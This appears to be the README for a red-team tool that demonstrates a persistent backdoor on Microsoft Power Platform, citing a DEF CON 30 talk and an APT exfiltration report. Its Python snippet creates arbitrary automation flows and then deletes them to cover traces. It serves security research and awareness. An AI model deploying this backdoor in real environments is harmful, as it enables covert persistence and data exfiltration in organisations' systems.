# Install a backdoor

A demo showing how to maintain persistency on Power Platform by installing an automation factory that creates, executes and deletes arbitrary commands.

## Description

This capability was first presented at [DEFCON30](https://forum.defcon.org/node/242003):

[![DEF CON 30 - Michael Bargury - Low Code High Risk - Enterprise Domination via Low Code Abuse](https://img.youtube.com/vi/D3A62Rzozq4/0.jpg)](https://www.youtube.com/watch?v=D3A62Rzozq4&t=1474s)

Inspired by a 2020 APT-related incident ([Microsoft DART report](https://www.microsoft.com/en-us/security/blog/wp-content/uploads/2020/03/then-there-were-six.pdf), [Analysis focused on Power Automate](https://www.zenity.io/hackers-abuse-low-code-platforms-and-turn-them-against-their-owners/)):
> Threat actors create rules in the company's IT environment to automate data exfiltration to a third-party cloud storage solution.

## Usage

```python
from powerful.cli import FlowFactory, EXAMPLE
POST_URL = ""
factory = FlowFactory(post_url=POST_URL)

flow = factory.create_flow(
    environment_id=EXAMPLE["environment"], 
    flow_display_name=EXAMPLE["flowDisplayName"], 
    flow_definition=EXAMPLE["flowDefinition"], 
    flow_state=EXAMPLE["flowState"], 
    connection_references=EXAMPLE["connectionReferences"]
)

factory.delete_flow(environment_id=EXAMPLE["environment"], flow_id=flow["name"])
```
